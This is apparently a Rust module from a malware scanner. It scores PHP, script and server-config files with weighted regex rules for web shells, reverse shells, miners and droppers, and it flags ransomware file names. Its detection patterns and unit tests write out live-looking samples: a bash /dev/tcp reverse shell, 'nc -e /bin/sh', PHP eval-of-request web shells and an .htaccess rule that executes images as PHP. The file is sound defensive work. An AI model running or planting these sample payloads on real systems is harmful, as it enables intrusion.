//! Content rules for web shells, reverse shells and droppers.
//!
//! Every rule has a weight. A file is reported when the weights of the rules
//! it matches add up to [`ALERT_THRESHOLD`]. Strong indicators (request input
//! passed straight to `eval`, known web shell markers) reach the threshold on
//! their own; weak ones (`shell_exec`, `error_reporting(0)`) only count in
//! combination, because plenty of legitimate PHP uses them.

use std::{path::Path, sync::OnceLock};

use regex::bytes::{RegexSet, RegexSetBuilder};

/// Score at which a file is reported.
pub const ALERT_THRESHOLD: u32 = 10;

/// Score at which a finding is considered critical rather than a warning.
pub const CRITICAL_THRESHOLD: u32 = 15;

/// Weak indicators (weight below this) add up only in files up to
/// `WEAK_SIGNAL_MAX_BYTES`. Large bundles (phar archives, generated
/// libraries) contain every weak pattern somewhere by sheer size; web shells
/// that rely on weak signals alone are small. Strong indicators and known
/// markers count at any size.
pub const STRONG_WEIGHT: u32 = 5;
pub const WEAK_SIGNAL_MAX_BYTES: usize = 256 * 1024;

/// What kind of file is being scanned, which decides the applicable rules.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum FileClass {
    /// PHP and other server-side web code.
    Web,
    /// Shell, Python, Perl scripts.
    Script,
    /// `.htaccess` and `.user.ini`.
    ServerConfig,
    /// Anything else (used for files in temporary directories).
    Other,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Scope {
    /// PHP only.
    Web,
    /// Every file type.
    Any,
    /// `.htaccess` / `.user.ini` only.
    ServerConfig,
}

struct Rule {
    id: &'static str,
    weight: u32,
    scope: Scope,
    pattern: &'static str,
}

const RULES: &[Rule] = &[
    // --- PHP: strong indicators ---------------------------------------------
    Rule {
        id: "php-eval-decoded-payload",
        weight: 10,
        scope: Scope::Web,
        pattern: r"(?:^|[^\w$>:\\])(?:eval|assert)\s*\(\s*@?\s*(?:base64_decode|gzinflate|gzuncompress|gzdecode|str_rot13|convert_uudecode|hex2bin)\s*\(",
    },
    Rule {
        id: "php-exec-request-input",
        weight: 10,
        scope: Scope::Web,
        pattern: r"(?:^|[^\w$>:\\])(?:eval|assert|system|exec|shell_exec|passthru|popen|proc_open|pcntl_exec)\s*\(\s*@?\s*(?:stripslashes\s*\(\s*|trim\s*\(\s*)?\$_(?:GET|POST|REQUEST|COOKIE|SERVER|FILES)\b",
    },
    Rule {
        id: "php-call-request-input",
        weight: 10,
        scope: Scope::Web,
        pattern: r#"\$_(?:GET|POST|REQUEST|COOKIE)\s*\[\s*['"]?[\w-]{1,64}['"]?\s*\]\s*\("#,
    },
    Rule {
        id: "php-create-function-request-input",
        weight: 10,
        scope: Scope::Web,
        pattern: r"create_function\s*\([^)]{0,200}\$_(?:GET|POST|REQUEST|COOKIE)",
    },
    Rule {
        id: "php-preg-replace-eval",
        weight: 8,
        scope: Scope::Web,
        pattern: r#"preg_replace\s*\(\s*['"][^'"]{0,200}/[a-z]*e[a-z]*['"]\s*,"#,
    },
    Rule {
        id: "known-webshell-marker",
        weight: 10,
        scope: Scope::Any,
        pattern: r"(?:FilesMan|b374k|c99shell|r57shell|IndoXploit|wso_version|WSOsetcookie|p0wny@shell|0byt3m1n1|AnonymousFox|ALFA_DATA|alfacgiapi)",
    },
    // --- PHP: weaker indicators, count in combination ------------------------
    Rule {
        id: "php-long-base64-decoded",
        weight: 5,
        scope: Scope::Web,
        pattern: r#"base64_decode\s*\(\s*['"][A-Za-z0-9+/=]{2000}"#,
    },
    Rule {
        id: "php-nested-decoding",
        weight: 5,
        scope: Scope::Web,
        pattern: r"(?:gzinflate|gzuncompress|gzdecode|str_rot13|strrev)\s*\(\s*(?:base64_decode|gzinflate|str_rot13|strrev)\s*\(",
    },
    Rule {
        id: "php-request-input-written-to-file",
        weight: 5,
        scope: Scope::Web,
        pattern: r"(?:file_put_contents|fwrite|fputs)\s*\([^;]{0,200}\$_(?:GET|POST|REQUEST|COOKIE)",
    },
    Rule {
        id: "php-hex-escaped-string",
        weight: 3,
        scope: Scope::Web,
        pattern: r"(?:\\x[0-9a-f]{2}){32}",
    },
    Rule {
        id: "php-chr-chain",
        weight: 3,
        scope: Scope::Web,
        pattern: r"chr\s*\(\s*\d+\s*\)\s*\.\s*chr\s*\(\s*\d+\s*\)\s*\.\s*chr\s*\(\s*\d+\s*\)\s*\.\s*chr",
    },
    Rule {
        id: "php-shell-function",
        weight: 2,
        scope: Scope::Web,
        pattern: r"\b(?:shell_exec|passthru|proc_open|popen|pcntl_exec)\s*\(",
    },
    Rule {
        id: "php-system-recon",
        weight: 2,
        scope: Scope::Web,
        pattern: r"\b(?:php_uname|posix_getpwuid|posix_getgrgid)\s*\(",
    },
    Rule {
        id: "php-upload-handler",
        weight: 2,
        scope: Scope::Web,
        pattern: r"move_uploaded_file\s*\(",
    },
    Rule {
        id: "php-errors-silenced",
        weight: 1,
        scope: Scope::Web,
        pattern: r"error_reporting\s*\(\s*0\s*\)",
    },
    Rule {
        id: "php-no-time-limit",
        weight: 1,
        scope: Scope::Web,
        pattern: r"set_time_limit\s*\(\s*0\s*\)",
    },
    // --- Any file: reverse shells, miners, droppers ----------------------------
    Rule {
        id: "reverse-shell-bash",
        weight: 10,
        scope: Scope::Any,
        pattern: r"(?:ba)?sh\s+-i\s*[>&0-9 ]*/dev/(?:tcp|udp)/",
    },
    Rule {
        id: "dev-tcp-socket",
        weight: 3,
        scope: Scope::Any,
        pattern: r"/dev/(?:tcp|udp)/[\w.\-]+/\d+",
    },
    Rule {
        id: "reverse-shell-netcat",
        weight: 10,
        scope: Scope::Any,
        pattern: r"\b(?:nc|ncat|netcat)\b[^\n]{0,80}\s-[ec]\s+/?(?:bin/)?(?:ba)?sh\b",
    },
    Rule {
        id: "reverse-shell-socat",
        weight: 10,
        scope: Scope::Any,
        pattern: r"socat\b[^\n]{0,120}exec:[^\n]{0,40}(?:ba)?sh",
    },
    Rule {
        id: "reverse-shell-python",
        weight: 10,
        scope: Scope::Any,
        pattern: r"(?s)socket\.socket\(.{0,400}?(?:pty\.spawn|os\.dup2)",
    },
    Rule {
        id: "reverse-shell-perl",
        weight: 10,
        scope: Scope::Any,
        pattern: r#"(?s)use\s+Socket.{0,400}?exec\s*\(?\s*['"]/bin/(?:ba)?sh"#,
    },
    Rule {
        id: "miner-pool-url",
        weight: 10,
        scope: Scope::Any,
        pattern: r"stratum\+(?:tcp|ssl|tls)://",
    },
    Rule {
        id: "download-and-execute",
        weight: 6,
        scope: Scope::Any,
        pattern: r"(?:curl|wget)\b[^\n|;]{0,200}\|\s*(?:ba)?sh\b",
    },
    Rule {
        id: "make-temp-file-executable",
        weight: 4,
        scope: Scope::Any,
        pattern: r"chmod\s+(?:\+x|[0-7]?[0-7]?[0-7]?7)\s+/(?:tmp|var/tmp|dev/shm)/",
    },
    // --- Server configuration ----------------------------------------------------
    Rule {
        id: "htaccess-php-in-media-files",
        weight: 10,
        scope: Scope::ServerConfig,
        pattern: r"(?:AddType|AddHandler|SetHandler)[^\n]{0,80}(?:php|x-httpd)[^\n]{0,80}\.(?:jpe?g|png|gif|ico|txt|svg|webp)\b",
    },
    Rule {
        id: "auto-prepend-from-temp",
        weight: 10,
        scope: Scope::ServerConfig,
        pattern: r#"auto_(?:prepend|append)_file\s*=?\s*['"]?/(?:tmp|var/tmp|dev/shm)/"#,
    },
];

struct CompiledSet {
    set: RegexSet,
    rules: Vec<&'static Rule>,
}

struct Compiled {
    web: CompiledSet,
    script: CompiledSet,
    server_config: CompiledSet,
}

fn compile(filter: impl Fn(Scope) -> bool) -> CompiledSet {
    let rules: Vec<&'static Rule> = RULES.iter().filter(|r| filter(r.scope)).collect();
    // ASCII-only classes: the patterns are ASCII, and Unicode `\w`/`\s` with
    // case folding make the lazy DFA thrash (0.6 MB/s instead of ~220 MB/s
    // on a 590 MB CMS corpus, same matches).
    let set = RegexSetBuilder::new(rules.iter().map(|r| r.pattern))
        .case_insensitive(true)
        .unicode(false)
        .size_limit(64 * 1024 * 1024)
        .dfa_size_limit(64 * 1024 * 1024)
        .build()
        .expect("built-in web shell rules must compile");
    CompiledSet { set, rules }
}

fn compiled() -> &'static Compiled {
    static COMPILED: OnceLock<Compiled> = OnceLock::new();
    COMPILED.get_or_init(|| Compiled {
        web: compile(|s| matches!(s, Scope::Web | Scope::Any)),
        script: compile(|s| s == Scope::Any),
        server_config: compile(|s| matches!(s, Scope::ServerConfig | Scope::Any)),
    })
}

/// Result of scanning one file.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Finding {
    pub score: u32,
    pub rules: Vec<&'static str>,
}

impl Finding {
    pub fn is_critical(&self) -> bool {
        self.score >= CRITICAL_THRESHOLD
    }
}

/// Decides how a file should be scanned based on its name. `None` means the
/// file is not interesting in a web root (images, CSS, archives...).
pub fn classify(path: &Path) -> Option<FileClass> {
    let name = path.file_name()?.to_str()?.to_ascii_lowercase();
    if name == ".htaccess" || name == ".user.ini" {
        return Some(FileClass::ServerConfig);
    }
    let ext = name.rsplit_once('.')?.1;
    match ext {
        "php" | "php3" | "php4" | "php5" | "php7" | "php8" | "phtml" | "pht" | "phar" | "inc" => {
            Some(FileClass::Web)
        }
        "sh" | "bash" | "py" | "pl" | "cgi" => Some(FileClass::Script),
        _ => None,
    }
}

/// Scans file content. Returns a finding when the score reaches the threshold.
pub fn scan_bytes(data: &[u8], class: FileClass) -> Option<Finding> {
    let finding = score_bytes(data, class);
    (finding.score >= ALERT_THRESHOLD).then_some(finding)
}

/// Scores file content without applying the threshold, so the score can be
/// combined with other engines (YARA).
pub fn score_bytes(data: &[u8], class: FileClass) -> Finding {
    let compiled = compiled();
    let set = match class {
        FileClass::Web => &compiled.web,
        FileClass::ServerConfig => &compiled.server_config,
        FileClass::Script | FileClass::Other => &compiled.script,
    };
    let large = data.len() > WEAK_SIGNAL_MAX_BYTES;
    let matched: Vec<&'static Rule> = set
        .set
        .matches(data)
        .into_iter()
        .map(|i| set.rules[i])
        .filter(|r| !large || r.weight >= STRONG_WEIGHT)
        .collect();
    Finding {
        score: matched.iter().map(|r| r.weight).sum(),
        rules: matched.iter().map(|r| r.id).collect(),
    }
}

/// True for ELF executables.
pub fn is_elf(head: &[u8]) -> bool {
    head.starts_with(b"\x7fELF")
}

/// Extensions appended by common ransomware families.
const RANSOM_EXTENSIONS: &[&str] = &[
    "locked",
    "encrypted",
    "crypted",
    "crypt",
    "enc1",
    "lockbit",
    "lockbit3",
    "akira",
    "basta",
    "royal",
    "ryk",
    "wncry",
    "wnry",
    "conti",
    "babyk",
    "blackcat",
    "hive",
    "clop",
    "rhysida",
    "play",
    "cactus",
    "monti",
    "kraken",
    "cl0p",
    "rans0m",
    "pay2key",
    "djvu",
    "medusa",
];

/// True when a file name looks like a ransomware-encrypted file
/// (`report.pdf.locked`). Only names with at least two extensions count, so
/// a lone `notes.crypt` file is not flagged.
pub fn has_ransomware_extension(name: &str) -> bool {
    let lower = name.to_ascii_lowercase();
    let mut parts = lower.rsplit('.');
    let (Some(last), Some(_), Some(_)) = (parts.next(), parts.next(), parts.next()) else {
        return false;
    };
    RANSOM_EXTENSIONS.contains(&last)
}

/// True for typical ransom note file names (`README_TO_DECRYPT.txt`,
/// `HOW_TO_RESTORE_FILES.html`, `_readme.txt`).
pub fn is_ransom_note_name(name: &str) -> bool {
    let lower = name.to_ascii_lowercase();
    let Some((stem, ext)) = lower.rsplit_once('.') else {
        return false;
    };
    if !matches!(ext, "txt" | "html" | "htm" | "hta" | "url" | "rtf") {
        return false;
    }
    let decrypt = stem.contains("decrypt") || stem.contains("ransom");
    let restore = (stem.contains("restore") || stem.contains("recover"))
        && (stem.contains("file") || stem.contains("data"));
    let djvu = stem == "_readme";
    decrypt || restore || djvu
}

#[cfg(test)]
mod tests {
    use super::*;

    fn web(code: &str) -> Option<Finding> {
        scan_bytes(code.as_bytes(), FileClass::Web)
    }

    /// Lines from clean Bitrix and Matomo releases that used to be flagged.
    #[test]
    fn longer_names_and_methods_are_not_exec() {
        for code in [
            "<?php $size = doubleval($_REQUEST['file_size']);",
            "<?php $q = doubleval($_REQUEST[$arParams['QUANTITY']]);",
            "<?php $r = $uploader->setSignature($s)->exec($_REQUEST['mode'] ?? '');",
            "<?php $ua = new OperatingSystem($_SERVER['HTTP_USER_AGENT']);",
            "<?php $x = Foo::exec($_GET['a']); $y = \\Bar\\system($_POST['b']);",
        ] {
            assert!(web(code).is_none(), "{code}");
        }
        for code in [
            "<?php @eval($_POST['x']);",
            "<?php system($_GET['c']);",
            "<?php\neval(base64_decode('ZWNobyAxOw=='));",
            "<?php if(1){exec($_REQUEST['c']);}",
        ] {
            assert!(web(code).is_some(), "{code}");
        }
    }

    #[test]
    fn weak_signals_do_not_add_up_in_large_files() {
        let weak = "<?php error_reporting(0); set_time_limit(0); move_uploaded_file($a, $b); \
                    php_uname(); shell_exec('id'); echo chr(97).chr(98).chr(99).chr(100);";
        assert!(score_bytes(weak.as_bytes(), FileClass::Web).score >= 9);
        let mut large = weak.to_owned();
        large.push_str(&" ".repeat(WEAK_SIGNAL_MAX_BYTES));
        assert_eq!(score_bytes(large.as_bytes(), FileClass::Web).score, 0);
        let mut strong = large.clone();
        strong.push_str("@eval($_POST['x']);");
        assert!(web(&strong).is_some());
    }

    #[test]
    fn all_rules_compile() {
        let c = compiled();
        assert_eq!(
            c.web.rules.len() + c.server_config.rules.len() - c.script.rules.len(),
            RULES.len()
        );
    }

    #[test]
    fn detects_classic_web_shells() {
        assert!(web("<?php @eval($_POST['cmd']); ?>").is_some());
        assert!(web("<?php system($_GET['c']); ?>").is_some());
        assert!(web("<?php $_GET['f']($_GET['a']); ?>").is_some());
        assert!(web("<?php eval(base64_decode('ZWNobyAxOw==')); ?>").is_some());
        assert!(web("<?php eval(gzinflate(base64_decode($x))); ?>").is_some());
        assert!(web("<?php // FilesMan\n$auth_pass = '';").is_some());
    }

    #[test]
    fn ignores_ordinary_php() {
        let plugin = r#"<?php
            $data = base64_decode($encoded);
            $output = shell_exec('convert ' . escapeshellarg($file));
            if (move_uploaded_file($_FILES['upload']['tmp_name'], $target)) {
                echo json_encode(['ok' => true]);
            }
            error_reporting(0);
        "#;
        assert!(web(plugin).is_none());
    }

    #[test]
    fn weak_signals_add_up() {
        let dropper = r#"<?php error_reporting(0); set_time_limit(0);
            echo php_uname(); echo shell_exec($c);
            file_put_contents($f, $_POST['data']);"#;
        let finding = web(dropper).unwrap();
        assert!(finding.rules.contains(&"php-request-input-written-to-file"));
    }

    #[test]
    fn detects_reverse_shells_and_miners_in_any_file() {
        let s = |t: &str| scan_bytes(t.as_bytes(), FileClass::Other);
        assert!(s("bash -i >& /dev/tcp/203.0.113.9/4444 0>&1").is_some());
        assert!(s("nc 203.0.113.9 4444 -e /bin/sh").is_some());
        assert!(s("./x -o stratum+tcp://pool:3333").is_some());
        assert!(s("echo hello; ls -la /tmp").is_none());
        // A port check is not a reverse shell.
        assert!(s("timeout 1 bash -c 'echo > /dev/tcp/localhost/80'").is_none());
    }

    #[test]
    fn detects_malicious_htaccess() {
        let f = scan_bytes(
            b"AddType application/x-httpd-php .jpg",
            FileClass::ServerConfig,
        );
        assert!(f.is_some());
        assert!(scan_bytes(
            b"RewriteEngine On\nRewriteRule ^ index.php",
            FileClass::ServerConfig
        )
        .is_none());
    }

    #[test]
    fn recognises_ransomware_file_names() {
        assert!(has_ransomware_extension("invoice.pdf.locked"));
        assert!(has_ransomware_extension("db.sql.LOCKBIT"));
        assert!(!has_ransomware_extension("notes.crypt"));
        assert!(!has_ransomware_extension("archive.tar.gz"));
        assert!(is_ransom_note_name("README_TO_DECRYPT.txt"));
        assert!(is_ransom_note_name("HOW_TO_RESTORE_FILES.html"));
        assert!(is_ransom_note_name("_readme.txt"));
        assert!(!is_ransom_note_name("README.md"));
        assert!(!is_ransom_note_name("restore.sh"));
    }

    #[test]
    fn classifies_files() {
        assert_eq!(
            classify(Path::new("/var/www/x/index.PHP")),
            Some(FileClass::Web)
        );
        assert_eq!(
            classify(Path::new("/var/www/.htaccess")),
            Some(FileClass::ServerConfig)
        );
        assert_eq!(
            classify(Path::new("/srv/deploy.sh")),
            Some(FileClass::Script)
        );
        assert_eq!(classify(Path::new("/var/www/logo.png")), None);
        assert_eq!(classify(Path::new("/var/www/README")), None);
    }
}
